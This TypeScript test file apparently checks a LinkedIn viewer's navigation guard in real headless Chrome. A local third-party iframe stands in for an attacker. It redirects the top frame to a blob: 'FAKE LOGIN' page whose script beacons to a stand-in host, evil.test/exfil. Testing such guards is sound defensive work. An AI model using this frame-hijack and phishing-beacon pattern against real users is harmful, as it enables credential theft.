// I9 on real headless Chrome, for main-frame documents that no request shows: a third-party subframe (allowed to load
// anything) sends the view's main frame to a document of its own (`blob:`) or to about:blank after a click. Only
// www.linkedin.test and evil.test resolve, to local servers on free ports; every other name is NOTFOUND.
import { createServer, type Server } from 'node:http';
import { mkdtempSync, rmSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { chromium, type BrowserContext, type Page } from 'playwright';
import { afterAll, afterEach, beforeAll, describe, expect, it } from 'vitest';
import { guardNavigation } from './linkedin-viewer';
import { listening, port } from '../test/fixture-server';

const A = 'http://www.linkedin.test';
const EV = 'http://evil.test';
const WAIT_MS = 1_500;
const hits: string[] = [];
// window.URL: inside an inline handler a bare `URL` is document.URL.
const BLOB = `const u=window.URL.createObjectURL(new Blob(['<h1>FAKE LOGIN</h1><script>new Image().src=&quot;${EV}/exfil&quot;</script>'],{type:'text/html'}));top.location=u`;
const button = (onclick: string) => `<!doctype html><body style="margin:0"><button style="width:300px;height:100px" onclick="${onclick}">go</button>`;
const frame = (path: string) => `<!doctype html><body style="margin:0"><iframe style="position:absolute;left:0;top:0;width:400px;height:200px;border:0" src="${EV}${path}"></iframe>`;
const servers: Server[] = [
  createServer((q, s) => {
    s.setHeader('content-type', 'text/html');
    if (q.url === '/blob') return s.end(frame('/frame-blob'));
    if (q.url === '/blank') return s.end(frame('/frame-blank'));
    if (q.url === '/link') return s.end(`<a style="position:absolute;left:0;top:0;width:300px;height:100px;display:block" href="${EV}/via-link">x</a>`);
    s.end('<p>linkedin</p>');
  }).listen(0, '127.0.0.1'),
  createServer((q, s) => {
    hits.push(q.url ?? '');
    s.setHeader('content-type', 'text/html');
    if (q.url === '/frame-blob') return s.end(button(BLOB));
    if (q.url === '/frame-blank') return s.end(button("top.location='about:blank'"));
    s.end('<p>FOREIGN</p>');
  }).listen(0, '127.0.0.1'),
];
// The OS's free ports, read once listening: fixed ones collide with any other run of this spec on the machine.
const map = () => `MAP www.linkedin.test 127.0.0.1:${port(servers[0])}, MAP evil.test 127.0.0.1:${port(servers[1])}, MAP * ~NOTFOUND`;

let ctx: BrowserContext;
let dir: string;
let page: Page;
let unguard: (() => Promise<void>) | undefined;
beforeAll(async () => {
  await listening(servers);
  dir = mkdtempSync(join(tmpdir(), 'jh-i9-blob-'));
  ctx = await chromium.launchPersistentContext(dir, { channel: 'chrome', headless: true, viewport: { width: 1366, height: 900 }, args: [`--host-resolver-rules=${map()}`] });
}, 30_000);
afterEach(async () => {
  await unguard?.();
  unguard = undefined;
  for (const p of ctx.pages()) await p.close();
});
afterAll(async () => {
  await ctx?.close();
  servers.forEach((s) => s.close());
  rmSync(dir, { recursive: true, force: true });
});

const open = async (guarded: boolean, path: string) => {
  page = await ctx.newPage();
  if (guarded) unguard = await guardNavigation(page, ctx, ['linkedin.test']);
  await page.goto(`${A}${path}`);
  // The subframe's button is in place before the click.
  if (path !== '/link') {
    await expect.poll(() => page.frames().some((f) => f.url().startsWith(`${EV}/frame-`))).toBe(true);
    await page.frames().find((f) => f.url().startsWith(`${EV}/frame-`))?.waitForSelector('button');
  }
};
/** The viewer's click (CDP input on the view page: a user activation, which lets a cross-origin frame move the top). */
const click = async () => {
  const cdp = await ctx.newCDPSession(page);
  for (const type of ['mousePressed', 'mouseReleased'] as const) await cdp.send('Input.dispatchMouseEvent', { type, x: 50, y: 50, button: 'left', clickCount: 1, modifiers: 0 });
  await cdp.detach().catch(() => undefined);
};
const sleep = (ms: number) => new Promise((r) => setTimeout(r, ms));
/**
 * Clicks the subframe's button until the main frame leaves `from` or the page closes (a click right after load is
 * sometimes not hit-tested to the frame yet), for up to 5 s; then the main frame's URL, or 'closed'.
 */
const clickAndLand = async (from: string) => {
  for (let t = Date.now(); Date.now() - t < 5_000 && !page.isClosed() && page.url() === from; ) {
    await click().catch(() => undefined); // the page may close under the click
    for (let w = Date.now(); Date.now() - w < 500 && !page.isClosed() && page.url() === from; ) await sleep(20);
  }
  return page.isClosed() ? 'closed' : page.url();
};
/** Like clickAndLand, then up to 2 s for the guard's close to land: the commit is seen a few ms before the close. */
const clickAndClose = async (from: string) => {
  const landed = await clickAndLand(from);
  for (let t = Date.now(); Date.now() - t < 2_000 && !page.isClosed(); ) await sleep(20);
  return page.isClosed() ? 'closed' : landed;
};

describe('I9: a main frame sent to a document no request shows (real headless Chrome)', { timeout: 30_000 }, () => {
  // Each case runs unguarded first: it must land, or its guarded 'closed' would prove nothing.
  it.each([
    ['blob: from a third-party frame', '/blob', /^blob:http:\/\/evil\.test\//],
    ['about:blank after LinkedIn, from a third-party frame', '/blank', /^about:blank$/],
  ])('%s: lands unguarded; guarded, the view page closes', async (_n, path, lands) => {
    await open(false, path);
    expect(await clickAndLand(`${A}${path}`)).toMatch(lands);
    await page.close();
    await open(true, path);
    expect(await clickAndClose(`${A}${path}`)).toBe('closed');
  });

  it('a blocked main-frame hop (Chrome\'s own error page) keeps the view page open', async () => {
    await open(true, '/link');
    expect(await clickAndLand(`${A}/link`)).toBe('chrome-error://chromewebdata/');
    await sleep(WAIT_MS);
    expect(page.isClosed()).toBe(false);
    expect(hits).not.toContain('/via-link');
  });

  it('after uninstall the page is no longer watched: a blob: landing keeps it open', async () => {
    await open(true, '/blob');
    await unguard?.();
    unguard = undefined;
    expect(await clickAndLand(`${A}/blob`)).toMatch(/^blob:/);
  });
});
